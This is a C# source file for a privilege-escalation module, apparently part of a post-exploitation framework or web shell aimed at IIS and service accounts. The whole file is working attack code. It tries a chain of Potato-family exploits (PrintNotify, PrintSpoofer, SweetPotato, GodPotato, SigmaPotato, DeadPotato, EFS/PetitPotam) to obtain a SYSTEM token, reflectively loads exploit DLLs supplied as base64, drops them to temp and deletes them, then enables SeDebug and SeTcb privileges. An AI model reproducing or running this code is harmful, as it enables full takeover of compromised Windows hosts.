using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.CodeDom.Compiler;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;
using Microsoft.CSharp;
using Microsoft.Win32;

namespace Kx7Qm
{
    public sealed class TokenManagerModule
    {
        private static readonly object Sync = new object();

        public object info(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            bool supported = IntPtr.Size == 8 && Environment.OSVersion.Platform == PlatformID.Win32NT;
            o["success"] = true;
            o["module"] = "tokenmanager";
            o["typeName"] = "TokenManagerModule";
            o["supported"] = supported;
            o["tools"] = new string[] { "auto", "printnotify", "spooler", "sweetpotato", "godpotato", "sigmapotato", "deadpotato", "efs" };
            o["methods"] = new string[] { "info", "status", "prepare", "release" };
            o["active"] = TokenCtx.IsActive();
            o["isSystem"] = IsCurrentSystem();
            o["seImpersonateAvailable"] = HasPotatoPrivilege();
            o["reason"] = supported
                ? "in-process elevated SYSTEM token context (.NET potato assemblies, runtime-wide)"
                : "token manager requires Windows x64 CLR";
            return o;
        }

        public object status(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            try
            {
                FillStatus(o);
                o["success"] = true;
            }
            catch (Exception ex)
            {
                o["success"] = false;
                o["error"] = ex.Message;
            }
            return o;
        }

        public object list(IDictionary<string, object> args)
        {
            return status(args);
        }

        private static void FillStatus(Dictionary<string, object> o)
        {
            bool active = TokenCtx.IsActive();
            o["active"] = active;
            o["tool"] = TokenCtx.ActiveTool;
            o["contextId"] = TokenCtx.ActiveCtx;
            o["principal"] = TokenCtx.ActivePrincipal;
            o["tokenHandle"] = TokenCtx.ActiveHandle;
            if (active)
            {
                string cur = TokenCtx.CurrentUserNameOf(TokenCtx.Token);
                if (cur.Length > 0) o["currentUser"] = cur;
            }
        }

        public object prepare(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            try
            {
                lock (Sync)
                {
                    if (TokenCtx.IsActive())
                    {
                        o["success"] = true;
                        o["alreadyActive"] = true;
                        o["message"] = "SYSTEM 上下文已处于启用状态";
                        FillStatus(o);
                        return o;
                    }
                    bool win64 = IntPtr.Size == 8 && Environment.OSVersion.Platform == PlatformID.Win32NT;
                    if (!win64)
                    {
                        o["success"] = false;
                        o["error"] = "tokenmanager requires Windows x64 CLR";
                        o["message"] = o["error"];
                        return o;
                    }
                    if (!HasPotatoPrivilege())
                    {
                        o["success"] = false;
                        o["code"] = "MISSING_SEIMPERSONATE";
                        o["error"] = "当前进程令牌缺少 SeImpersonatePrivilege / SeAssignPrimaryTokenPrivilege（普通用户权限无法进行 Potato 提权；请在 IIS AppPool / 服务账户 / SYSTEM 上下文下使用）";
                        o["message"] = o["error"];
                        return o;
                    }
                    string tool = Util.StrArg(args, new string[] { "tool", "mode", "name" }, "auto").ToLowerInvariant();
                    List<string> tools = new List<string>();
                    if (tool.Length == 0 || tool == "auto")
                    {
                        tools.Add("printnotify");
                        tools.Add("spooler");
                        tools.Add("sweetpotato");
                        tools.Add("godpotato");
                        tools.Add("sigmapotato");
                        tools.Add("deadpotato");
                        tools.Add("efs");
                    }
                    else if (tool == "printnotify" || tool == "dcom" || tool == "dcompotato")
                    {
                        tools.Add("printnotify");
                        tools.Add("spooler");
                        tools.Add("sweetpotato");
                        tools.Add("godpotato");
                        tools.Add("sigmapotato");
                        tools.Add("deadpotato");
                        tools.Add("efs");
                    }
                    else if (tool == "spooler" || tool == "printspoofer" || tool == "gsln" || tool == "rprn")
                    {
                        tools.Add("spooler");
                    }
                    else if (tool == "sweetpotato")
                    {
                        tools.Add("sweetpotato");
                    }
                    else if (tool == "godpotato")
                    {
                        tools.Add("godpotato");
                    }
                    else if (tool == "sigma" || tool == "sigmapotato")
                    {
                        tools.Add("sigmapotato");
                    }
                    else if (tool == "dead" || tool == "deadpotato")
                    {
                        tools.Add("deadpotato");
                    }
                    else if (tool == "efs" || tool == "sharpesfpotato" || tool == "coercedpotato" || tool == "coerced" || tool == "petitpotam")
                    {
                        tools.Add("efs");
                    }
                    else
                    {
                        o["success"] = false;
                        o["error"] = "unsupported tool: " + tool + " (auto|printnotify|spooler|sweetpotato|godpotato|sigmapotato|deadpotato|efs|petitpotam)";
                        o["message"] = o["error"];
                        return o;
                    }
                    Dictionary<string, byte[]> supplied = new Dictionary<string, byte[]>(StringComparer.OrdinalIgnoreCase);
                    AddSupplied(args, supplied, "printnotify");
                    AddSupplied(args, supplied, "sweetpotato");
                    AddSupplied(args, supplied, "godpotato");
                    AddSupplied(args, supplied, "sigmapotato");
                    AddSupplied(args, supplied, "deadpotato");
                    AddSupplied(args, supplied, "efs");
                    AddSupplied(args, supplied, "spooler");
                    byte[] generic = PostEx3Util.DecodeB64(args, new string[] { "potatoBase64", "dllBase64" });
                    if (generic != null && generic.Length > 0 && tools.Count == 1 && !supplied.ContainsKey(tools[0]))
                    {
                        supplied[tools[0]] = generic;
                    }
                    StringBuilder log = new StringBuilder();
                    TokenAcquire.PrepareThreadPrivileges(log);
                    string ctxId = "ctx" + DateTime.UtcNow.Ticks.ToString("x");
                    for (int i = 0; i < tools.Count; i++)
                    {
                        string t = tools[i];
                        IntPtr tok = IntPtr.Zero;
                        try
                        {
                            byte[] tb;
                            supplied.TryGetValue(t, out tb);
                            if (t == "printnotify") tok = TokenAcquire.PrintNotify(log, tb);
                            else if (t == "spooler") tok = TokenAcquire.Spooler(log, tb);
                            else if (t == "sweetpotato") tok = TokenAcquire.SweetPotato(log, tb);
                            else if (t == "godpotato") tok = TokenAcquire.GodPotato(log, tb);
                            else if (t == "sigmapotato") tok = TokenAcquire.Sigma(log, tb);
                            else if (t == "deadpotato") tok = TokenAcquire.Dead(log, tb);
                            else if (t == "efs") tok = TokenAcquire.Efs(log, tb);
                        }
                        catch (Exception ex)
                        {
                            log.Append("[" + t + "] " + ex.GetType().Name + ": " + ex.Message + "\n");
                            tok = IntPtr.Zero;
                        }
                        if (tok != IntPtr.Zero)
                        {
                            Win32.EnablePrivilege(tok, "SeDebugPrivilege");
                            Win32.EnablePrivilege(tok, "SeTcbPrivilege");
                            string principal = TokenAcquire.TokenName(tok);
                            if (principal.Length == 0) principal = "NT AUTHORITY\\SYSTEM";
                            TokenCtx.SetToken(tok, t, ctxId, principal);
                            o["success"] = true;
                            o["active"] = true;
                            o["tool"] = t;
                            o["contextId"] = ctxId;
                            o["principal"] = principal;
                            o["tokenHandle"] = "0x" + tok.ToInt64().ToString("x");
                            o["log"] = log.ToString();
                            string cur = TokenCtx.CurrentUserNameOf(tok);
                            if (cur.Length > 0) o["currentUser"] = cur;
                            o["message"] = "SYSTEM 上下文已启用";
                            return o;
                        }
                    }
                    o["success"] = false;
                    o["error"] = "提权上下文创建失败（目标进程可能缺少 SeImpersonatePrivilege）";
                    o["log"] = log.ToString();
                    o["message"] = o["error"];
                }
            }
            catch (Exception ex)
            {
                o["success"] = false;
                o["error"] = "prepare failed: " + ex.Message;
                o["message"] = o["error"];
            }
            return o;
        }

        private static bool IsCurrentSystem()
        {
            try { return WindowsIdentity.GetCurrent().IsSystem; }
            catch (Exception) { return false; }
        }

        private static bool HasPotatoPrivilege()
        {
            if (IsCurrentSystem()) return true;
            IntPtr tok = IntPtr.Zero;
            try
            {
                if (!Win32.OpenProcessToken(Win32.GetCurrentProcess(), Win32.TOKEN_ADJUST_PRIVILEGES | Win32.TOKEN_QUERY, out tok) || tok == IntPtr.Zero)
                    return false;
                if (Win32.EnablePrivilege(tok, "SeImpersonatePrivilege")) return true;
                if (Win32.EnablePrivilege(tok, "SeAssignPrimaryTokenPrivilege")) return true;
                return false;
            }
            catch (Exception) { return false; }
            finally { if (tok != IntPtr.Zero) try { Win32.CloseHandle(tok); } catch (Exception) { } }
        }

        private static void AddSupplied(IDictionary<string, object> args, Dictionary<string, byte[]> supplied, string key)
        {
            byte[] b = PostEx3Util.DecodeB64(args, new string[] { key + "Base64", key + "DllBase64", key + "PotatoBase64" });
            if (b != null && b.Length > 0) supplied[key] = b;
        }

        public object release(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            try
            {
                lock (Sync)
                {
                    string prev = TokenCtx.ActiveCtx;
                    Win32.RevertToSelf();
                    IntPtr tok = TokenCtx.Token;
                    TokenCtx.Clear();
                    if (tok != IntPtr.Zero)
                    {
                        try { Win32.CloseHandle(tok); } catch (Exception) { }
                    }
                    o["success"] = true;
                    o["active"] = false;
                    o["released"] = true;
                    o["contextId"] = prev;
                    o["message"] = "SYSTEM 上下文已释放";
                }
            }
            catch (Exception ex)
            {
                o["success"] = false;
                o["error"] = ex.Message;
            }
            return o;
        }

        public object stop(IDictionary<string, object> args)
        {
            return release(args);
        }

        public object release_elevated_context(IDictionary<string, object> args)
        {
            return release(args);
        }
    }

    internal static class TokenAcquire
    {
        private static bool comSecDone = false;

        [DllImport("kernel32.dll")]
        private static extern IntPtr GetCurrentThread();
        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern IntPtr LoadLibraryW(string lpFileName);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool FreeLibrary(IntPtr hModule);
        [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
        private static extern IntPtr GetProcAddress(IntPtr hModule, string lpProcName);
        [DllImport("advapi32.dll", SetLastError = true)]
        private static extern bool ImpersonateSelf(int impersonationLevel);
        [UnmanagedFunctionPointer(CallingConvention.StdCall)]
        private delegate IntPtr SpoolerTokenFn();

        public static void PrepareThreadPrivileges(StringBuilder log)
        {
            IntPtr thr = IntPtr.Zero;
            try
            {
                if (!Win32.OpenThreadToken(GetCurrentThread(), Win32.TOKEN_ADJUST_PRIVILEGES | Win32.TOKEN_QUERY, true, out thr) || thr == IntPtr.Zero)
                {
                    try { ImpersonateSelf(2); } catch (Exception) { }
                    if (!Win32.OpenThreadToken(GetCurrentThread(), Win32.TOKEN_ADJUST_PRIVILEGES | Win32.TOKEN_QUERY, true, out thr))
                        thr = IntPtr.Zero;
                }
                if (thr == IntPtr.Zero)
                {
                    log.Append("[!] OpenThreadToken 失败: " + Marshal.GetLastWin32Error() + "\n");
                    return;
                }
                bool imp = Win32.EnablePrivilege(thr, "SeImpersonatePrivilege");
                bool assign = Win32.EnablePrivilege(thr, "SeAssignPrimaryTokenPrivilege");
                bool dbg = Win32.EnablePrivilege(thr, "SeDebugPrivilege");
                log.Append("[*] 线程令牌权限: SeImpersonate=" + imp + " SeAssignPrimaryToken=" + assign + " SeDebug=" + dbg + "\n");
            }
            catch (Exception ex)
            {
                log.Append("[!] PrepareThreadPrivileges: " + Root(ex) + "\n");
            }
            finally
            {
                if (thr != IntPtr.Zero) try { Win32.CloseHandle(thr); } catch (Exception) { }
            }
        }

        public static IntPtr Spooler(StringBuilder log, byte[] bytes)
        {
            string path = "";
            IntPtr mod = IntPtr.Zero;
            try
            {
                if (bytes == null || bytes.Length == 0) bytes = Res.Read("GslnRprn.dll");
                if (bytes == null || bytes.Length == 0)
                {
                    log.Append("[!] GslnRprn.dll 模块不可用（未随调用下发 DLL）\n");
                    return IntPtr.Zero;
                }
                string dir = Path.Combine(Path.GetTempPath(), "wstmp_asm");
                if (!Directory.Exists(dir)) Directory.CreateDirectory(dir);
                path = Path.Combine(dir, "GslnRprn_" + Guid.NewGuid().ToString("N") + ".dll");
                File.WriteAllBytes(path, bytes);
                mod = LoadLibraryW(path);
                if (mod == IntPtr.Zero)
                {
                    log.Append("[!] Spooler LoadLibrary 失败: " + Marshal.GetLastWin32Error() + "\n");
                    return IntPtr.Zero;
                }
                IntPtr fn = GetProcAddress(mod, "GslSpoolerToken");
                if (fn == IntPtr.Zero)
                {
                    log.Append("[!] Spooler 找不到导出 GslSpoolerToken\n");
                    return IntPtr.Zero;
                }
                SpoolerTokenFn call = (SpoolerTokenFn)Marshal.GetDelegateForFunctionPointer(fn, typeof(SpoolerTokenFn));
                IntPtr raw = call();
                if (raw == IntPtr.Zero)
                {
                    log.Append("[!] Spooler/PrintSpoofer: 没有拿到 SYSTEM 令牌\n");
                    return IntPtr.Zero;
                }
                IntPtr dup = DupAndPriv(raw, log, "Spooler(PrintSpoofer)");
                if (dup != IntPtr.Zero) log.Append("[*] Spooler(PrintSpoofer) 令牌就绪: 0x" + dup.ToInt64().ToString("x") + "\n");
                return dup;
            }
            catch (Exception ex)
            {
                log.Append("[!] Spooler: " + Root(ex) + "\n");
                return IntPtr.Zero;
            }
            finally
            {
                if (mod != IntPtr.Zero) try { FreeLibrary(mod); } catch (Exception) { }
                if (path.Length > 0) try { File.Delete(path); } catch (Exception) { }
            }
        }

        [DllImport("ole32.dll")]
        private static extern int CoInitializeEx(IntPtr pvReserved, uint dwCoInit);
        [DllImport("ole32.dll")]
        private static extern int CoCreateInstance(ref Guid rclsid, IntPtr pUnkOuter, uint dwClsContext, ref Guid riid, out IntPtr ppv);
        [DllImport("ole32.dll")]
        private static extern int CoInitializeSecurity(IntPtr pSecDesc, int cAuthSvc, IntPtr asAuthSvc, IntPtr pReserved1, uint dwAuthnLevel, uint dwImpLevel, IntPtr pAuthList, uint dwCapabilities, IntPtr pReserved3);

        private static void EnsureComSecurity(StringBuilder log)
        {
            if (comSecDone) return;
            comSecDone = true;
            try { CoInitializeEx(IntPtr.Zero, 0); } catch (Exception) { }
            int hr = CoInitializeSecurity(IntPtr.Zero, -1, IntPtr.Zero, IntPtr.Zero, 2, 3, IntPtr.Zero, 8, IntPtr.Zero);
            if (hr != 0 && hr != unchecked((int)0x80010119))
            {
                log.Append("[!] CoInitializeSecurity hr=0x" + hr.ToString("x") + "\n");
            }
        }

        public static string TokenName(IntPtr token)
        {
            try
            {
                using (WindowsIdentity wi = new WindowsIdentity(token))
                {
                    return wi.Name;
                }
            }
            catch (Exception)
            {
                return "";
            }
        }

        private static IntPtr DupAndPriv(IntPtr raw, StringBuilder log, string label)
        {
            IntPtr dup;
            if (!Win32.DuplicateTokenEx(raw, Win32.TOKEN_ALL_ACCESS, IntPtr.Zero, Win32.SECURITY_IMPERSONATION, Win32.TOKEN_IMPERSONATION, out dup) || dup == IntPtr.Zero)
            {
                log.Append("[!] " + label + " DuplicateTokenEx 失败: " + Marshal.GetLastWin32Error() + "\n");
                return IntPtr.Zero;
            }
            if (Win32.EnablePrivilege(dup, "SeDebugPrivilege"))
            {
                log.Append("[*] SeDebugPrivilege enabled (" + label + ")\n");
            }
            else
            {
                log.Append("[!] " + label + " 令牌上启用 SeDebugPrivilege 失败: " + Marshal.GetLastWin32Error() + "\n");
            }
            return dup;
        }

        public static IntPtr PrintNotify(StringBuilder log, byte[] bytes)
        {
            try
            {
                if (bytes == null || bytes.Length == 0) bytes = Res.Read("PrintNotifyPotato.dll");
                if (bytes == null || bytes.Length == 0)
                {
                    log.Append("[!] PrintNotifyPotato 模块不可用（未随调用下发 DLL）\n");
                    return IntPtr.Zero;
                }
                Assembly asm = Assembly.Load(bytes);
                EnsureComSecurity(log);
                Type fakeT = asm.GetType("PrintNotifyPotato.FakeIUnknown", true);
                StringBuilder sb = new StringBuilder();
                object fake = Activator.CreateInstance(fakeT, new object[] { sb, "cmd /c whoami", new byte[] { 0xC3 } });
                IntPtr pUnk = (IntPtr)fakeT.GetMethod("CreatePointerMoniker").Invoke(fake, null);
                Guid clsid = new Guid("854A20FB-2D44-457D-992F-EF13785D2B51");
                Guid iidUnknown = new Guid("00000000-0000-0000-C000-000000000046");
                IntPtr pCom;
                int hr = CoCreateInstance(ref clsid, IntPtr.Zero, 4, ref iidUnknown, out pCom);
                if (hr != 0)
                {
                    log.Append("[!] PrintNotify CoCreateInstance hr=0x" + hr.ToString("x") + "\n");
                    return IntPtr.Zero;
                }
                Guid iidCpc = typeof(System.Runtime.InteropServices.ComTypes.IConnectionPointContainer).GUID;
                IntPtr pCpc;
                hr = Marshal.QueryInterface(pCom, ref iidCpc, out pCpc);
                Marshal.Release(pCom);
                if (hr != 0)
                {
                    log.Append("[!] PrintNotify QI(IConnectionPointContainer) hr=0x" + hr.ToString("x") + "\n");
                    return IntPtr.Zero;
                }
                System.Runtime.InteropServices.ComTypes.IConnectionPointContainer cpc =
                    (System.Runtime.InteropServices.ComTypes.IConnectionPointContainer)
                    Marshal.GetTypedObjectForIUnknown(pCpc, typeof(System.Runtime.InteropServices.ComTypes.IConnectionPointContainer));
                System.Runtime.InteropServices.ComTypes.IEnumConnectionPoints en;
                cpc.EnumConnectionPoints(out en);
                System.Runtime.InteropServices.ComTypes.IConnectionPoint[] cps = new System.Runtime.InteropServices.ComTypes.IConnectionPoint[1];
                IntPtr pFetched = Marshal.AllocHGlobal(4);
                en.Next(1, cps, pFetched);
                int fetched = Marshal.ReadInt32(pFetched);
                Marshal.FreeHGlobal(pFetched);
                if (fetched < 1 || cps[0] == null)
                {
                    log.Append("[!] PrintNotify: no connection point\n");
                    return IntPtr.Zero;
                }
                int cookie;
                cps[0].Advise(Marshal.GetObjectForIUnknown(pUnk), out cookie);
                try { cps[0].Unadvise(cookie); } catch (Exception) { }
                WindowsIdentity wid = fakeT.GetMethod("GetSystemIdentity").Invoke(fake, null) as WindowsIdentity;
                if (wid == null)
                {
                    log.Append("[!] PrintNotify: 没有拿到 SYSTEM 身份\n");
                    return IntPtr.Zero;
                }
                IntPtr dup = DupAndPriv(wid.Token, log, "PrintNotify(DCOM)");
                if (dup != IntPtr.Zero) log.Append("[*] PrintNotify(DCOM) 令牌就绪: 0x" + dup.ToInt64().ToString("x") + "\n");
                return dup;
            }
            catch (Exception ex)
            {
                log.Append("[!] PrintNotify: " + Root(ex) + "\n");
                return IntPtr.Zero;
            }
        }

        public static IntPtr SweetPotato(StringBuilder log, byte[] bytes)
        {
            try
            {
                if (bytes == null || bytes.Length == 0) bytes = Res.Read("SweetPotato.dll");
                if (bytes == null || bytes.Length == 0)
                {
                    log.Append("[!] SweetPotato 模块不可用（未随调用下发 DLL）\n");
                    return IntPtr.Zero;
                }
                Assembly asm = Assembly.Load(bytes);
                Type apiT = asm.GetType("SweetPotato.PotatoAPI", true);
                Guid clsid = new Guid("4991D34B-80A1-4291-83B6-3328366B9097");
                IntPtr raw = IntPtr.Zero;
                for (int mode = 0; mode < 2 && raw == IntPtr.Zero; mode++)
                {
                    bool fakeWinRM = mode == 1;
                    object api = Activator.CreateInstance(apiT, new object[] { clsid, (ushort)6666, fakeWinRM });
                    try
                    {
                        bool ok = (bool)apiT.GetMethod("TriggerDCOM").Invoke(api, null);
                        log.Append("[*] SweetPotato(" + (fakeWinRM ? "BITS/WinRM" : "DCOM") + ") Trigger=" + ok + "\n");
                    }
                    catch (Exception ex)
                    {
                        log.Append("[!] SweetPotato trigger: " + Root(ex) + "\n");
                    }
                    object tokObj = apiT.GetProperty("Token").GetValue(api, null);
                    raw = tokObj is IntPtr ? (IntPtr)tokObj : IntPtr.Zero;
                }
                if (raw == IntPtr.Zero)
                {
                    log.Append("[!] SweetPotato: 没有拿到令牌\n");
                    return IntPtr.Zero;
                }
                IntPtr dup = DupAndPriv(raw, log, "SweetPotato");
                if (dup != IntPtr.Zero) log.Append("[*] SweetPotato 令牌就绪: 0x" + dup.ToInt64().ToString("x") + "\n");
                return dup;
            }
            catch (Exception ex)
            {
                log.Append("[!] SweetPotato: " + Root(ex) + "\n");
                return IntPtr.Zero;
            }
        }

        public static IntPtr GodPotato(StringBuilder log, byte[] bytes)
        {
            try
            {
                if (bytes == null || bytes.Length == 0) bytes = Res.Read("GodPotato.dll");
                if (bytes == null || bytes.Length == 0)
                {
                    log.Append("[!] GodPotato 模块不可用（未随调用下发 DLL）\n");
                    return IntPtr.Zero;
                }
                Assembly asm = Assembly.Load(bytes);
                Type ctxType = asm.GetType("GodPotato.NativeAPI.GodPotatoContext", true);
                Type trigType = asm.GetType("GodPotato.NativeAPI.GodPotatoUnmarshalTrigger", true);
                object ctx = null;
                try
                {
                    ctx = Activator.CreateInstance(ctxType, new object[] { TextWriter.Null, Guid.NewGuid().ToString() });
                    ctxType.GetMethod("HookRPC", new Type[0]).Invoke(ctx, null);
                    ctxType.GetMethod("Start", new Type[0]).Invoke(ctx, null);
                    object trig = Activator.CreateInstance(trigType, new object[] { ctx });
                    try { trigType.GetMethod("Trigger", new Type[0]).Invoke(trig, null); }
                    catch (Exception ex) { log.Append("[!] GodPotato trigger: " + Root(ex) + "\n"); }
                    MethodInfo getToken = ctxType.GetMethod("GetToken", new Type[0]);
                    object identityObj = null;
                    DateTime deadline = DateTime.UtcNow.AddSeconds(15);
                    while (identityObj == null)
                    {
                        identityObj = getToken.Invoke(ctx, null);
                        if (identityObj != null || DateTime.UtcNow > deadline) break;
                        Thread.Sleep(100);
                    }
                    WindowsIdentity wid = identityObj as WindowsIdentity;
                    if (wid == null)
                    {
                        log.Append("[!] GodPotato: 没有拿到 SYSTEM 令牌 (ImpersonateNamedPipeClient / 管道客户端未连接)\n");
                        return IntPtr.Zero;
                    }
                    IntPtr dup = DupAndPriv(wid.Token, log, "GodPotato");
                    if (dup != IntPtr.Zero) log.Append("[*] GodPotato 令牌就绪: 0x" + dup.ToInt64().ToString("x") + "\n");
                    return dup;
                }
                finally
                {
                    if (ctx != null)
                    {
                        try { ctxType.GetMethod("Stop", new Type[0]).Invoke(ctx, null); } catch (Exception) { }
                    }
                }
            }
            catch (Exception ex)
            {
                log.Append("[!] GodPotato: " + Root(ex) + "\n");
                return IntPtr.Zero;
            }
        }

        public static IntPtr Sigma(StringBuilder log, byte[] bytes)
        {
            return RpcPotato(bytes, "SigmaPotato.dll", "NativeAPI.SigmaPotatoContext", "NativeAPI.SigmaPotatoUnmarshalTrigger", "SigmaPotato", log);
        }

        public static IntPtr Dead(StringBuilder log, byte[] bytes)
        {
            return RpcPotato(bytes, "DeadPotato.dll", "DeadPotato.NativeAPI.GodPotatoContext", "DeadPotato.NativeAPI.GodPotatoUnmarshalTrigger", "DeadPotato", log);
        }

        private static IntPtr RpcPotato(byte[] bytes, string resourceName, string ctxTypeName, string trigTypeName, string label, StringBuilder log)
        {
            try
            {
                if (bytes == null || bytes.Length == 0) bytes = Res.Read(resourceName);
                if (bytes == null || bytes.Length == 0)
                {
                    log.Append("[!] " + label + " 模块不可用（未随调用下发 DLL）\n");
                    return IntPtr.Zero;
                }
                Assembly asm = Assembly.Load(bytes);
                Type ctxType = asm.GetType(ctxTypeName, true);
                Type trigType = asm.GetType(trigTypeName, true);
                object ctx = null;
                try
                {
                    ctx = Activator.CreateInstance(ctxType, new object[] { TextWriter.Null, Guid.NewGuid().ToString() });
                    ctxType.GetMethod("HookRPC", new Type[0]).Invoke(ctx, null);
                    ctxType.GetMethod("Start", new Type[0]).Invoke(ctx, null);
                    object trig = Activator.CreateInstance(trigType, new object[] { ctx });
                    try { trigType.GetMethod("Trigger", new Type[0]).Invoke(trig, null); }
                    catch (Exception ex) { log.Append("[!] " + label + " trigger: " + Root(ex) + "\n"); }
                    MethodInfo getToken = ctxType.GetMethod("GetToken", new Type[0]);
                    object identityObj = null;
                    DateTime deadline = DateTime.UtcNow.AddSeconds(15);
                    while (identityObj == null)
                    {
                        identityObj = getToken.Invoke(ctx, null);
                        if (identityObj != null || DateTime.UtcNow > deadline) break;
                        Thread.Sleep(100);
                    }
                    WindowsIdentity wid = identityObj as WindowsIdentity;
                    if (wid == null)
                    {
                        log.Append("[!] " + label + ": 没有拿到 SYSTEM 令牌\n");
                        return IntPtr.Zero;
                    }
                    IntPtr dup = DupAndPriv(wid.Token, log, label);
                    if (dup != IntPtr.Zero) log.Append("[*] " + label + " 令牌就绪: 0x" + dup.ToInt64().ToString("x") + "\n");
                    return dup;
                }
                finally
                {
                    if (ctx != null)
                    {
                        try { ctxType.GetMethod("Stop", new Type[0]).Invoke(ctx, null); } catch (Exception) { }
                    }
                }
            }
            catch (Exception ex)
            {
                log.Append("[!] " + label + ": " + Root(ex) + "\n");
                return IntPtr.Zero;
            }
        }

        public static IntPtr Efs(StringBuilder log, byte[] bytes)
        {
            try
            {
                if (bytes == null || bytes.Length == 0) bytes = Res.Read("SharpEfsPotato.dll");
                if (bytes == null || bytes.Length == 0)
                {
                    log.Append("[!] SharpEfsPotato 模块不可用（未随调用下发 DLL）\n");
                    return IntPtr.Zero;
                }
                Assembly asm = Assembly.Load(bytes);
                Type t = asm.GetType("SharpEfsPotatoNs.GslInProc", true);
                IntPtr raw = IntPtr.Zero;
                Exception last = null;
                try
                {
                    MethodInfo m = t.GetMethod("GetSystemTokenSpooler", BindingFlags.Public | BindingFlags.Static);
                    object r = m.Invoke(null, null);
                    raw = r is IntPtr ? (IntPtr)r : IntPtr.Zero;
                }
                catch (Exception ex) { last = ex; }
                if (raw == IntPtr.Zero)
                {
                    try
                    {
                        MethodInfo m = t.GetMethod("GetSystemTokenEfs", BindingFlags.Public | BindingFlags.Static);
                        object r = m.Invoke(null, null);
                        raw = r is IntPtr ? (IntPtr)r : IntPtr.Zero;
                    }
                    catch (Exception ex) { last = ex; }
                }
                if (raw == IntPtr.Zero)
                {
                    log.Append("[!] SharpEfsPotato: 没有拦截到 SYSTEM 认证" + (last != null ? " (" + Root(last) + ")" : "") + "\n");
                    return IntPtr.Zero;
                }
                IntPtr dup = DupAndPriv(raw, log, "EFS");
                if (dup != IntPtr.Zero) log.Append("[*] EFS 令牌就绪: 0x" + dup.ToInt64().ToString("x") + "\n");
                return dup;
            }
            catch (Exception ex)
            {
                log.Append("[!] SharpEfsPotato: " + Root(ex) + "\n");
                return IntPtr.Zero;
            }
        }

        private static string Root(Exception e)
        {
            Exception cur = e;
            while (cur.InnerException != null && cur.InnerException != cur) cur = cur.InnerException;
            return cur.GetType().Name + ": " + cur.Message;
        }
    }

    internal sealed class PostExTokenHook : Runtime.ITokenHook
    {
        public bool IsActive()
        {
            return TokenCtx.IsActive();
        }
        public bool Enter() { return TokenCtx.Enter(); }
        public void Leave() { TokenCtx.Leave(); }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("tokenmanager", new TokenManagerModule());
            Runtime.TokenHook = new PostExTokenHook();
        }
    }
}
